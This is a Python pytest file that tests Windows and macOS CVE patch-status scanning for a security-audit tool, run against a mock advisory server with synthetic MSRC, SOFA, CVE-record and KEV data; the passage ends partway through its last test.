"""Windows (MSRC) and macOS (SOFA) CVE scans, with a fake advisory server.

All data is synthetic: product names follow Microsoft's public naming, while KB
numbers, builds, CVE identifiers and dates are made up.
"""

from __future__ import annotations

import json
import re
from pathlib import Path
from typing import Any
from urllib.parse import unquote

import httpx
import pytest

from deb_sec_audit.cli import _os_patch_summary
from deb_sec_audit.correlator import correlate
from deb_sec_audit.cve_scanner import (
    CVEScanResult,
    LocalOSVCache,
    OSPatchStatus,
    PackageFinding,
    Vulnerability,
)
from deb_sec_audit.hardening import ListeningSocket
from deb_sec_audit.html_report import render_html
from deb_sec_audit.macos_cve import (
    SOFA_URL,
    MacHost,
    mac_host,
    scan_macos,
    slim_feed,
    version_key,
)
from deb_sec_audit.os_advisories import (
    CVE_RECORDS_URL,
    KEV_URL,
    FeedClient,
    cve_record_url,
    details_from_record,
    flag_known_exploited,
    impact_statement,
    load_kev,
)
from deb_sec_audit.patch_advice import os_update_comments
from deb_sec_audit.remediate import generate_script
from deb_sec_audit.remediate_windows import generate_powershell_script
from deb_sec_audit.sarif import build_sarif
from deb_sec_audit.windows_cve import (
    CVRF_UPDATES_URL,
    SUG_API,
    MSRCClient,
    WindowsHost,
    component,
    msrc_product_name,
    parse_build,
    row_status,
    scan_windows,
    slim_row,
    windows_host,
)
from test_sarif import assert_valid_sarif

W11 = "Windows 11 Version 24H2 for x64-based Systems"
W11_26H1 = "Windows 11 version 26H1 for x64-based Systems"  # MSRC's own lower-case "version"


# --------------------------------------------------------------------------------------
# Fake advisory server
# --------------------------------------------------------------------------------------


def msrc_row(
    cve: str,
    release: str,
    *,
    product: str = W11,
    severity: str = "Important",
    impact: str = "Elevation of Privilege",
    score: str = "7.8",
    kbs: tuple[tuple[str, str, str], ...] = (),
) -> dict[str, Any]:
    return {
        "cveNumber": cve,
        "releaseNumber": release,
        "product": product,
        "productId": 10001,
        "severity": severity,
        "impact": impact,
        "baseScore": score,
        "vectorString": "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
        "kbArticles": [
            {"articleName": kb, "fixedBuildNumber": build, "downloadName": name}
            for kb, build, name in kbs
        ],
    }


LCU = "Security Update"
HOTPATCH = "Security Hotpatch Update"
SEP = (("5000100", "10.0.26100.1000", LCU),)
OCT = (("5000200", "10.0.26100.2000", LCU), ("5000201", "10.0.26100.1900", HOTPATCH))
NOV = (("5000300", "10.0.26100.3000", LCU), ("5000301", "10.0.26100.2900", HOTPATCH))

MSRC_ROWS: list[dict[str, Any]] = [
    msrc_row("CVE-2026-0101", "2026-Sep", kbs=SEP),
    msrc_row(
        "CVE-2026-0201",
        "2026-Oct",
        severity="Critical",
        impact="Remote Code Execution",
        score="8.8",
        kbs=OCT,
    ),
    msrc_row(
        "CVE-2026-0202",
        "2026-Oct",
        severity="Moderate",
        impact="Information Disclosure",
        score="5.5",
        kbs=OCT,
    ),
    msrc_row("CVE-2026-0203", "2026-Oct", kbs=(("5000299", "", LCU),)),  # no build: unknown
    msrc_row(
        "CVE-2026-0301",
        "2026-Nov",
        severity="Critical",
        impact="Remote Code Execution",
        score="9.8",
        kbs=NOV,
    ),
    msrc_row("CVE-2026-0302", "2026-Nov", kbs=NOV),
    msrc_row("CVE-2026-0303", "2026-Nov", kbs=NOV),
    msrc_row(
        "CVE-2026-0304",
        "2026-Nov",
        severity="Low",
        impact="Denial of Service",
        score="3.3",
        kbs=NOV,
    ),
    msrc_row(
        "CVE-2026-0401", "2026-Nov", product=W11_26H1, kbs=(("5000400", "10.0.28000.500", LCU),)
    ),
]
MSRC_TITLES = {
    "CVE-2026-0101": ("Windows Kernel Elevation of Privilege Vulnerability", "Windows Kernel"),
    "CVE-2026-0201": (
        "Windows Remote Desktop Services Remote Code Execution Vulnerability",
        "Windows Remote Desktop",
    ),
    "CVE-2026-0202": ("Windows Kernel Information Disclosure Vulnerability", "Windows Kernel"),
    "CVE-2026-0301": ("Windows SMB Server Remote Code Execution Vulnerability", "Windows SMB"),
    "CVE-2026-0302": ("Windows SMB Client Elevation of Privilege Vulnerability", "Windows SMB"),
    "CVE-2026-0303": ("Windows Kernel Elevation of Privilege Vulnerability", "Windows Kernel"),
    "CVE-2026-0304": ("Windows TCP/IP Denial of Service Vulnerability", "Windows TCP/IP"),
}


def record(
    cve: str,
    *,
    cna: float | None = None,
    adp: float | None = None,
    v4: float | None = None,
    description: str = "The issue was addressed with improved checks. This issue is fixed in "
    "a newer release. An app may be able to gain root privileges.",
) -> dict[str, Any]:
    cna_block: dict[str, Any] = {
        "providerMetadata": {"shortName": "vendor"},
        "descriptions": [{"lang": "en", "value": description}],
        "metrics": [],
    }
    if cna is not None:
        cna_block["metrics"].append({"cvssV3_1": {"baseScore": cna, "vectorString": "CVSS:3.1/X"}})
    adp_blocks: list[dict[str, Any]] = []
    if adp is not None:
        adp_blocks.append(
            {
                "providerMetadata": {"shortName": "CISA-ADP"},
                "metrics": [{"cvssV3_1": {"baseScore": adp, "vectorString": "CVSS:3.1/Y"}}],
            }
        )
    if v4 is not None:
        adp_blocks.append(
            {
                "providerMetadata": {"shortName": "CISA-ADP"},
                "metrics": [{"cvssV4_0": {"baseScore": v4, "vectorString": "CVSS:4.0/Z"}}],
            }
        )
    return {"cveMetadata": {"cveId": cve}, "containers": {"cna": cna_block, "adp": adp_blocks}}


def sofa_release(name: str, version: str, date: str, cves: dict[str, bool]) -> dict[str, Any]:
    return {
        "UpdateName": name,
        "ProductVersion": version,
        "ReleaseDate": f"{date}T00:00:00Z",
        "SecurityInfo": f"https://support.example.com/{version}",
        "CVEs": cves,
        "ActivelyExploitedCVEs": [c for c, exploited in cves.items() if exploited],
        "ReleaseType": "OS",
    }


def sofa_os(name: str, releases: list[dict[str, Any]]) -> dict[str, Any]:
    latest = releases[0]
    return {
        "OSVersion": name,
        "Latest": {
            "ProductVersion": latest["ProductVersion"],
            "Build": "00X000",
            "ReleaseDate": latest["ReleaseDate"],
        },
        "SecurityReleases": releases,
    }


SOFA = {
    "OSVersions": [
        sofa_os(
            "Tahoe 26",
            [
                sofa_release(
                    "macOS Tahoe 26.3",
                    "26.3",
                    "2026-11-09",
                    {"CVE-2026-1003": True, "CVE-2026-1004": False},
                ),
                sofa_release("macOS Tahoe 26.2", "26.2", "2026-09-15", {"CVE-2026-1002": False}),
                sofa_release("macOS Tahoe 26.1", "26.1", "2026-07-20", {"CVE-2026-1001": False}),
            ],
        ),
        sofa_os(
            "Sequoia 15",
            [
                sofa_release(
                    "macOS Sequoia 15.8",
                    "15.8",
                    "2026-11-09",
                    {"CVE-2026-1004": False, "CVE-2026-1005": False},
                ),
                sofa_release("macOS Sequoia 15.4", "15.4", "2026-03-31", {"CVE-2026-1006": False}),
                sofa_release("macOS Sequoia 15.3", "15.3", "2026-01-27", {"CVE-2026-1007": False}),
            ],
        ),
        sofa_os(
            "Sonoma 14",
            [sofa_release("macOS Sonoma 14.8", "14.8", "2026-11-09", {"CVE-2026-1004": False})],
        ),
        sofa_os(
            "Ventura 13",
            [sofa_release("macOS Ventura 13.7", "13.7", "2025-08-20", {"CVE-2026-1008": False})],
        ),
    ]
}
RECORDS = {
    "CVE-2026-1001": record("CVE-2026-1001", adp=7.8),
    "CVE-2026-1003": record("CVE-2026-1003", adp=9.8),
    "CVE-2026-1004": record("CVE-2026-1004", v4=5.3),
    "CVE-2026-1005": record("CVE-2026-1005", cna=6.1, adp=7.5),
    "CVE-2026-1006": record("CVE-2026-1006", adp=4.3),
    "CVE-2026-1007": record("CVE-2026-1007", adp=3.1),
    "CVE-2026-1008": record("CVE-2026-1008", adp=8.1),
    # CVE-2026-1002 has no published record: the server answers 404.
}


class FakeAdvisories:
    """Serves MSRC, SOFA, CVE records and CISA KEV from the tables above."""

    PAGE = 2  # small pages so paging (@odata.nextLink) is exercised

    def __init__(self) -> None:
        self.releases = [
            {
                "ID": "2026-Nov",
                "InitialReleaseDate": "2026-11-10T08:00:00Z",
                "CurrentReleaseDate": "2026-11-20T08:00:00Z",
            },
            {
                "ID": "2026-Oct",
                "InitialReleaseDate": "2026-10-13T07:00:00Z",
                "CurrentReleaseDate": "2026-10-20T07:00:00Z",
            },
            {
                "ID": "2026-Sep",
                "InitialReleaseDate": "2026-09-08T07:00:00Z",
                "CurrentReleaseDate": "2026-09-08T07:00:00Z",
            },
        ]
        self.kev = ["CVE-2026-0302", "CVE-2026-1004"]
        self.rows = list(MSRC_ROWS)
        self.calls: list[str] = []

    def transport(self) -> httpx.MockTransport:
        return httpx.MockTransport(self.handler)

    def client(self) -> FeedClient:
        return FeedClient(transport=self.transport(), max_workers=2)

    def count(self, fragment: str) -> int:
        return sum(1 for call in self.calls if fragment in unquote(call))

    def handler(self, request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        self.calls.append(url)
        if url == CVRF_UPDATES_URL:
            return httpx.Response(200, json={"value": self.releases})
        if url.startswith(f"{SUG_API}/affectedProduct"):
            return self._affected(request)
        if url.startswith(f"{SUG_API}/vulnerability"):
            cves = re.findall(r"'([^']+)'", request.url.params["$filter"])
            rows = [
                {"cveNumber": c, "cveTitle": MSRC_TITLES[c][0], "tag": MSRC_TITLES[c][1]}
                for c in cves
                if c in MSRC_TITLES
            ]
            return httpx.Response(200, json={"value": rows})
        if url == KEV_URL:
            vulns = [{"cveID": c} for c in self.kev]
            return httpx.Response(200, json={"catalogVersion": "1", "vulnerabilities": vulns})
        if url == SOFA_URL:
            return httpx.Response(200, json=SOFA)
        if url.startswith(CVE_RECORDS_URL):
            cve = url.rsplit("/", 1)[1].removesuffix(".json")
            if cve in RECORDS:
                return httpx.Response(200, json=RECORDS[cve])
        return httpx.Response(404, json={"error": "not found"})

    def _affected(self, request: httpx.Request) -> httpx.Response:
        params = request.url.params
        flt = params["$filter"]
        release = re.search(r"releaseNumber eq '([^']+)'", flt)
        product = re.search(r"product eq '([^']+)'", flt)
        tokens = re.findall(r"contains\(product,'([^']+)'\)", flt)
        rows = [
            r
            for r in self.rows
            if (release is None or r["releaseNumber"] == release.group(1))
            and (product is None or r["product"] == product.group(1))  # case-sensitive
            and all(t in r["product"] for t in tokens)
        ]
        skip = int(params.get("$skip", "0"))
        size = int(params.get("$top", str(self.PAGE)))
        page = rows[skip : skip + size]
        body: dict[str, Any] = {"value": page}
        if skip + size < len(rows):  # like the real service, even after $top
            next_url = request.url.copy_merge_params({"$skip": str(skip + size)})
            body["@odata.nextLink"] = str(next_url)
        return httpx.Response(200, json=body)


class Clock:
    def __init__(self) -> None:
        self.now = 1_000_000.0

    def __call__(self) -> float:
        return self.now


def no_network() -> FeedClient:
    def refuse(request: httpx.Request) -> httpx.Response:
        raise AssertionError(f"unexpected network call: {request.url}")

    return FeedClient(transport=httpx.MockTransport(refuse))


def host(ubr: int, hotfixes: tuple[str, ...] = ()) -> WindowsHost:
    return WindowsHost(W11, (10, 0, 26100, ubr), frozenset(hotfixes))


# --------------------------------------------------------------------------------------
# Windows: product names and per-CVE status
# --------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("facts", "expected"),
    [
        ({"build": "26100", "display_version": "24H2", "arch": "AMD64"}, W11),
        (
            {"build": "26100", "display_version": "24H2", "arch": "ARM64"},
            "Windows 11 Version 24H2 for ARM64-based Systems",
        ),
        ({"build": "26100", "display_version": "24H2"}, W11),  # pre-v0.5 facts: x64
        (
            {"build": "19045", "display_version": "22H2", "arch": "x86"},
            "Windows 10 Version 22H2 for 32-bit Systems",
        ),
        (
            {"build": "17763", "release_id": "1809", "arch": "AMD64"},
            "Windows 10 Version 1809 for x64-based Systems",
        ),
        ({"build": "10240", "arch": "AMD64"}, "Windows 10 for x64-based Systems"),
        (
            {
                "build": "26100",
                "caption": "Microsoft Windows Server 2025 Datacenter",
                "product_type": 3,
                "installation_type": "Server",
            },
            "Windows Server 2025",
        ),
        (
            {"build": "20348", "product_type": 2, "installation_type": "Server Core"},
            "Windows Server 2022 (Server Core installation)",
        ),
        (
            {
                "build": "9600",
                "caption": "Microsoft Windows Server 2012 R2 Standard",
                "product_type": 3,
            },
            "Windows Server 2012 R2",
        ),
        (
            {"build": "25398", "product_type": 3, "installation_type": "Server Core"},
            "Windows Server 2022, 23H2 Edition (Server Core installation)",
        ),
        ({"build": "30000", "product_type": 3}, None),  # unknown server build, no year
        ({"build": "26100", "arch": "AMD64"}, None),  # client without a release name
        ({"display_version": "24H2"}, None),
    ],
)
def test_msrc_product_names(facts: dict[str, Any], expected: str | None) -> None:
    assert msrc_product_name(facts) == expected


def test_windows_host_from_collected_facts() -> None:
    target = windows_host(
        {
            "caption": "Microsoft Windows 11 Pro",
            "version": "10.0.26100",
            "build": "26100",
            "product_type": 1,
            "display_version": "24H2",
            "ubr": 2605,
            "arch": "AMD64",
            "hotfix_ids": ["KB5000300", "kb5000201", ""],
        }
    )
    assert target == WindowsHost(W11, (10, 0, 26100, 2605), frozenset({"5000300", "5000201"}))
    assert target.build_text == "10.0.26100.2605"
    assert windows_host({"build": "26100", "display_version": "24H2"}) is None  # no UBR
    assert parse_build("10.0.26100.2605") == (10, 0, 26100, 2605)
    assert parse_build("10.0.26100") is None and parse_build("") is None


def test_row_status_by_build_kb_and_hotpatch() -> None:
    nov = slim_row(MSRC_ROWS[5])  # CVE-2026-0302: LCU .3000, hotpatch .2900
    assert row_status(nov, host(3000)) == "fixed"
    assert row_status(nov, host(3050)) == "fixed"
    assert row_status(nov, host(2950)) == "missing"  # above the hotpatch build: not enough
    assert row_status(nov, host(1500, ("5000301",))) == "fixed"  # hotpatch KB installed
    assert row_status(nov, host(1500, ("5000300",))) == "fixed"  # LCU KB installed
    assert row_status(slim_row(MSRC_ROWS[3]), host(1500)) == "unknown"  # no build listed


def test_component_from_title() -> None:
    assert (
        component("Windows SMB Server Remote Code Execution Vulnerability", "Windows SMB", "x")
        == "Windows SMB Server"
    )
    assert component(
        "Windows Kernel-Mode Driver Elevation of Privilege Vulnerability", "", "x"
    ) == ("Windows Kernel-Mode Driver")
    assert component("", "Windows Installer", "Spoofing") == "Windows Installer"
    assert component("", "", "Spoofing") == "Windows (Spoofing)"


# --------------------------------------------------------------------------------------
# Windows: scans
# --------------------------------------------------------------------------------------


def test_up_to_date_host_checks_only_the_newest_release(tmp_path: Path) -> None:
    fake = FakeAdvisories()
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(host(3050), cache, client=fake.client())
    patch = result.os_patch
    assert patch is not None and patch.up_to_date and patch.supported is True
    assert patch.checked_releases == ["2026-Nov"]
    assert patch.latest == "10.0.26100.3000" and patch.latest_update == "KB5000300"
    assert patch.latest_release == "2026-Nov"
    assert result.findings == [] and result.errors == []
    assert result.source == "msrc" and result.ecosystem == f"MSRC:{W11}"
    assert fake.count(KEV_URL) == 0 and fake.count("/vulnerability") == 0


def test_one_month_behind_reports_components_kbs_and_exploited(tmp_path: Path) -> None:
    fake = FakeAdvisories()
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(host(2100), cache, client=fake.client())
    patch = result.os_patch
    assert patch is not None
    assert patch.checked_releases == ["2026-Nov", "2026-Oct"]  # October is installed: stop
    assert patch.missing_updates == ["KB5000300 (2026-Nov, build 10.0.26100.3000)"]
    by_component = {f.package: f for f in result.findings}
    assert set(by_component) == {
        "Windows SMB Server",
        "Windows SMB Client",
        "Windows Kernel",
        "Windows TCP/IP",
    }
    smb = by_component["Windows SMB Server"].vulnerabilities[0]
    assert smb.id == "CVE-2026-0301" and smb.severity == "CRITICAL"
    assert smb.severity_source == "vendor" and smb.base_score == 9.5 and smb.cvss_score == 9.8
    assert smb.fixed_in == "KB5000300 (build 10.0.26100.3000)"
    assert smb.url == "https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-0301"
    assert smb.summary == "Windows SMB Server Remote Code Execution Vulnerability"
    client_vuln = by_component["Windows SMB Client"].vulnerabilities[0]
    assert client_vuln.exploited and client_vuln.severity == "HIGH"
    assert by_component["Windows TCP/IP"].max_severity == "LOW"
    assert result.exploited_cves == ["CVE-2026-0302"]
    assert result.findings[0].package == "Windows SMB Server"  # most severe first
    finding = by_component["Windows Kernel"]
    assert finding.version == "10.0.26100.2100" and finding.source == W11
    assert finding.resolution == "msrc" and finding.source_version == "10.0.26100.3000"
    assert fake.count("$skip=") >= 1  # November needed a second page
    data = result.to_dict()
    assert data["os_patch"]["up_to_date"] is False
    assert data["exploited_cves"] == ["CVE-2026-0302"]
    assert data["findings"][0]["vulnerabilities"][0]["fixed_in"].startswith("KB5000300")


def test_two_months_behind_walks_back_and_counts_undetermined(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(host(1500), cache, client=FakeAdvisories().client())
    patch = result.os_patch
    assert patch is not None
    assert patch.checked_releases == ["2026-Nov", "2026-Oct", "2026-Sep"]
    assert patch.missing_updates == [
        "KB5000300 (2026-Nov, build 10.0.26100.3000)",
        "KB5000200 (2026-Oct, build 10.0.26100.2000)",
    ]
    assert patch.undetermined == 1  # CVE-2026-0203 names no build
    cves = {c for f in result.findings for c in f.cves}
    assert cves == {f"CVE-2026-0{n}" for n in (201, 202, 301, 302, 303, 304)}
    rdp = next(f for f in result.findings if f.package == "Windows Remote Desktop Services")
    assert rdp.vulnerabilities[0].fixed_in == "KB5000200 (build 10.0.26100.2000)"


def test_installed_hotpatch_counts_but_hotpatch_build_alone_does_not(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        hot = scan_windows(host(1950, ("5000301",)), cache, client=FakeAdvisories().client())
        near = scan_windows(host(2950), cache, client=FakeAdvisories().client())
    assert hot.os_patch is not None and hot.os_patch.up_to_date
    assert near.os_patch is not None and not near.os_patch.up_to_date


def test_cache_is_reused_until_msrc_revises_a_release(tmp_path: Path) -> None:
    clock = Clock()
    fake = FakeAdvisories()
    with LocalOSVCache(tmp_path / "c.db", clock=clock) as cache:
        first = scan_windows(host(2100), cache, client=fake.client())
        assert first.cache_misses == 2 and first.cache_hits == 0
        again = scan_windows(host(2100), cache, client=no_network())
        assert again.cache_hits == 2 and again.cache_misses == 0
        assert [f.package for f in again.findings] == [f.package for f in first.findings]

        fake.releases[0]["CurrentReleaseDate"] = "2026-11-25T08:00:00Z"  # revised
        clock.now += 2 * 24 * 3600  # release list expired
        before = fake.count("releaseNumber")
        revised = scan_windows(host(2100), cache, client=fake.client())
        assert revised.cache_misses == 1 and revised.cache_hits == 1  # only November
        assert fake.count("releaseNumber") > before


def test_offline_scan_uses_cache_and_reports_what_is_missing(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        empty = scan_windows(host(2100), cache, offline=True)
        assert empty.findings == [] and empty.offline
        assert any("not cached (offline mode)" in e for e in empty.errors)

        scan_windows(host(2100), cache, client=FakeAdvisories().client())
        offline = scan_windows(host(2100), cache, offline=True)
    assert offline.errors == []
    assert {f.package for f in offline.findings} >= {"Windows SMB Server", "Windows SMB Client"}
    assert offline.exploited_cves == ["CVE-2026-0302"]


def test_product_spelling_is_resolved_case_insensitively(tmp_path: Path) -> None:
    target = WindowsHost("Windows 11 Version 26H1 for x64-based Systems", (10, 0, 28000, 400))
    fake = FakeAdvisories()
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(target, cache, client=fake.client())
        assert result.os_patch is not None and result.os_patch.product == W11_26H1
        assert [c for f in result.findings for c in f.cves] == ["CVE-2026-0401"]
        assert fake.count("contains(product") == 1
        scan_windows(target, cache, client=fake.client())
    assert fake.count("contains(product") == 1  # the spelling is cached


def test_month_opened_before_patch_tuesday_is_not_end_of_support(tmp_path: Path) -> None:
    # Seen live on 5 December 2026: MSRC's December release existed with Azure and
    # open-source CVEs only, days before Patch Tuesday (8 December).
    clock = Clock()
    fake = FakeAdvisories()
    fake.releases.insert(
        0,
        {
            "ID": "2026-Dec",
            "InitialReleaseDate": "2026-12-02T00:00:00Z",
            "CurrentReleaseDate": "2026-12-05T01:30:00Z",
        },
    )
    fake.rows.append(msrc_row("CVE-2026-0501", "2026-Dec", product="Azure Portal"))
    with LocalOSVCache(tmp_path / "c.db", clock=clock) as cache:
        early = scan_windows(host(3050), cache, client=fake.client())
        patch = early.os_patch
        assert patch is not None and patch.up_to_date and patch.supported is True
        assert patch.checked_releases == ["2026-Dec", "2026-Nov"]
        assert patch.latest_release == "2026-Nov"
        assert not any("out of support" in note for note in early.notes)
        offline = scan_windows(host(3050), cache, offline=True)  # the probe is cached
        assert offline.os_patch is not None and offline.os_patch.supported is True

        # Patch Tuesday: Windows updates are out, but none for this Windows release.
        fake.rows.append(
            msrc_row(
                "CVE-2026-0502",
                "2026-Dec",
                product="Windows Server 2025",
                kbs=(("5000500", "10.0.26100.4000", LCU),),
            )
        )
        fake.releases[0]["CurrentReleaseDate"] = "2026-12-08T18:00:00Z"
        clock.now += 2 * 24 * 3600  # release list expired
        later = scan_windows(host(3050), cache, client=fake.client())
    assert later.os_patch is not None and later.os_patch.supported is False
    assert any(
        note.startswith(f"MSRC published Windows updates in 2026-Dec but none for {W11}")
        for note in later.notes
    )


def test_newest_release_with_nothing_to_compare_is_not_determined(tmp_path: Path) -> None:
    # A December release whose rows name no fixed build, for a KB that is not installed:
    # nothing shows whether December's update is in, so this is not "up to date".
    fake = FakeAdvisories()
    fake.releases.insert(
        0,
        {
            "ID": "2026-Dec",
            "InitialReleaseDate": "2026-12-08T18:00:00Z",
            "CurrentReleaseDate": "2026-12-08T18:00:00Z",
        },
    )
    fake.rows.append(msrc_row("CVE-2026-0601", "2026-Dec", kbs=(("5000600", "", LCU),)))
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(host(3050), cache, client=fake.client())
    patch = result.os_patch
    assert patch is not None and patch.latest_release == "2026-Dec"
    assert patch.undetermined == 1 and not patch.determined
    assert "not determined" in _os_patch_summary(result)


def test_unknown_product_is_reported_not_raised(tmp_path: Path) -> None:
    target = WindowsHost("Windows Server 2016", (10, 0, 14393, 1))
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(target, cache, client=FakeAdvisories().client())
    assert result.os_patch is not None and result.os_patch.supported is False
    assert any("lists no security updates" in e for e in result.errors)


def test_network_failure_degrades_to_an_error(tmp_path: Path) -> None:
    def boom(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("unreachable", request=request)

    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(
            host(2100), cache, client=FeedClient(transport=httpx.MockTransport(boom))
        )
    assert result.findings == []
    assert any("release list unavailable" in e for e in result.errors)
    assert result.os_patch is not None and not result.os_patch.determined
    assert "not determined" in _os_patch_summary(result)


def unreachable() -> FeedClient:
    def boom(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("429 Too Many Requests", request=request)

    return FeedClient(transport=httpx.MockTransport(boom))


def test_failed_refresh_with_a_valid_cache_still_reports_up_to_date(tmp_path: Path) -> None:
    # Seen live on 5 December 2026: MSRC answered 429 to the release-list refresh. The
    # scan finished from the cache, but a patched laptop was shown as "not determined".
    clock = Clock()
    with LocalOSVCache(tmp_path / "c.db", clock=clock) as cache:
        scan_windows(host(3050), cache, client=FakeAdvisories().client())
        scan_macos(MacHost("26.3"), cache, client=FakeAdvisories().client())
        clock.now += 2 * 24 * 3600  # the cached lists are due for a refresh
        win = scan_windows(host(3050), cache, client=unreachable())
        mac = scan_macos(MacHost("26.3"), cache, client=unreachable())
    for result, warning in ((win, "release list refresh failed"), (mac, "using the cached")):
        assert result.findings == [] and any(warning in e for e in result.errors)
        patch = result.os_patch
        assert patch is not None and patch.determined and patch.up_to_date
        assert "up to date" in _os_patch_summary(result)
        assert result.to_dict()["os_patch"]["determined"] is True


def test_patch_level_without_any_data_is_not_determined(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        mac = scan_macos(MacHost("26.3"), cache, offline=True)
        win = scan_windows(host(3050), cache, offline=True)
    for result in (mac, win):
        assert result.os_patch is not None and not result.os_patch.determined
        assert "not determined" in _os_patch_summary(result)
    report = {"cve": {"os_patch": win.os_patch.to_dict()}}
    assert "not determined" in render_html(report)


def test_walk_stops_after_max_months(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_windows(host(1500), cache, client=FakeAdvisories().client(), max_months=1)
    assert result.os_patch is not None and result.os_patch.checked_releases == ["2026-Nov"]
    assert any("older than 1 months" in n for n in result.notes)


# --------------------------------------------------------------------------------------
# Shared feeds
# --------------------------------------------------------------------------------------


def test_cvss_precedence_and_impact_statement() -> None:
    assert details_from_record(RECORDS["CVE-2026-1005"]).score == 6.1  # CNA first
    adp = details_from_record(RECORDS["CVE-2026-1001"])
    assert (adp.score, adp.provider) == (7.8, "CISA-ADP")
    assert details_from_record(RECORDS["CVE-2026-1004"]).score == 5.3  # v4 when no v3
    assert details_from_record({}).score is None
    assert adp.summary == "An app may be able to gain root privileges."
    assert impact_statement("") == ""
    assert (
        cve_record_url("CVE-2026-112410") == f"{CVE_RECORDS_URL}/2026/112xxx/CVE-2026-112410.json"
    )
    assert cve_record_url("CVE-2026-0042") == f"{CVE_RECORDS_URL}/2026/0xxx/CVE-2026-0042.json"
    assert cve_record_url("GHSA-xxxx") is None


def test_kev_is_cached_and_survives_a_failed_refresh(tmp_path: Path) -> None:
    clock = Clock()
    with LocalOSVCache(tmp_path / "c.db", clock=clock) as cache:
        assert load_kev(cache, None, offline=True)[0] == frozenset()
        ids, note = load_kev(cache, FakeAdvisories().client(), offline=False)
        assert ids == {"CVE-2026-0302", "CVE-2026-1004"} and note is None
        clock.now += 3 * 24 * 3600

        def boom(request: httpx.Request) -> httpx.Response:
            raise httpx.ConnectError("unreachable", request=request)

        stale, note = load_kev(
            cache, FeedClient(transport=httpx.MockTransport(boom)), offline=False
        )
        assert stale == ids and note is not None and "cached catalog" in note
        assert cache.stats()["feeds"] == [{"feed": "kev", "entries": 1}]
        assert cache.clear() >= 1
        assert cache.stats()["feeds"] == []


def test_linux_advisories_listed_in_kev_are_exploited_and_critical(tmp_path: Path) -> None:
    # Found on WSL Ubuntu 26.04: an OSV advisory for a CVE in CISA KEV was rated HIGH.
    def linux_result() -> CVEScanResult:
        listed = Vulnerability(
            id="UBUNTU-CVE-2026-1004", severity="HIGH", cves=("CVE-2026-1004",), score=8.0
        )
        notice = Vulnerability(id="USN-9100-1", severity="HIGH", cves=("CVE-2026-1004",))
        other = Vulnerability(id="CVE-2026-1005", severity="MEDIUM", cves=("CVE-2026-1005",))
        finding = PackageFinding("libfoo1", "1.0-1", "foo", "1.0-1", (listed, notice, other))
        return CVEScanResult(ecosystem="Ubuntu:24.04:LTS", findings=[finding])

    with LocalOSVCache(tmp_path / "c.db") as cache:
        offline = linux_result()
        flag_known_exploited(offline, cache, offline=True)  # nothing cached yet
        assert offline.exploited_cves == [] and "KEV catalog not cached" in offline.notes[0]

        result = linux_result()
        flag_known_exploited(result, cache, offline=False, client=FakeAdvisories().client())
        again = linux_result()
        flag_known_exploited(again, cache, offline=True)  # now from the cache
    assert result.notes == [] and result.exploited_cves == ["CVE-2026-1004"]
    assert again.exploited_cves == ["CVE-2026-1004"]
    listed, notice, other = result.findings[0].vulnerabilities
    assert listed.exploited and notice.exploited and not other.exploited
    assert listed.severity == "HIGH"
    risk = correlate(result.findings, [], None).risks[0]
    assert risk.effective_risk == "CRITICAL"
    # Two advisories name the CVE: the note names it once.
    assert "Known exploited in the wild (CVE-2026-1004; CISA KEV" in risk.context_note


# --------------------------------------------------------------------------------------
# macOS
# --------------------------------------------------------------------------------------


def test_version_keys_order_rapid_security_responses() -> None:
    assert version_key("26.1") == ((26, 1, 0), "")
    assert version_key("13.4.1 (a)") == ((13, 4, 1), "a")
    assert version_key("13.4.1") < version_key("13.4.1 (a)") < version_key("13.4.2")  # type: ignore[operator]
    assert version_key("not a version") is None
    assert mac_host({"product_version": "26.2", "build": "25C1", "extra": "(a)"}) == MacHost(
        "26.2", "25C1", "(a)"
    )
    assert mac_host({"product_version": ""}) is None


def test_mac_missing_releases_with_scores_and_exploited(tmp_path: Path) -> None:
    fake = FakeAdvisories()
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_macos(MacHost("26.1"), cache, client=fake.client())
    patch = result.os_patch
    assert patch is not None
    assert patch.product == "macOS Tahoe 26" and patch.supported is True
    assert patch.latest == "26.3" and patch.latest_update == "macOS Tahoe 26.3"
    assert patch.missing_updates == ["macOS Tahoe 26.3", "macOS Tahoe 26.2"]
    releases = {f.package: f for f in result.findings}
    assert set(releases) == {"macOS Tahoe 26.3", "macOS Tahoe 26.2"}
    newest = {v.id: v for v in releases["macOS Tahoe 26.3"].vulnerabilities}
    assert newest["CVE-2026-1003"].severity == "CRITICAL" and newest["CVE-2026-1003"].exploited
    assert newest["CVE-2026-1003"].base_score == 9.8
    assert newest["CVE-2026-1004"].severity == "MEDIUM" and newest["CVE-2026-1004"].exploited  # KEV
    assert newest["CVE-2026-1003"].url == "https://support.example.com/26.3"
    assert newest["CVE-2026-1003"].fixed_in == "macOS Tahoe 26.3"
    unscored = releases["macOS Tahoe 26.2"].vulnerabilities[0]
    assert unscored.id == "CVE-2026-1002" and unscored.severity == "UNKNOWN"  # 404 record
    assert releases["macOS Tahoe 26.2"].version == "26.1"
    assert releases["macOS Tahoe 26.2"].resolution == "apple"
    assert result.exploited_cves == ["CVE-2026-1003", "CVE-2026-1004"]
    assert result.errors == [] and result.source == "apple"


def test_mac_up_to_date_and_rapid_security_response(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        current = scan_macos(MacHost("26.3"), cache, client=FakeAdvisories().client())
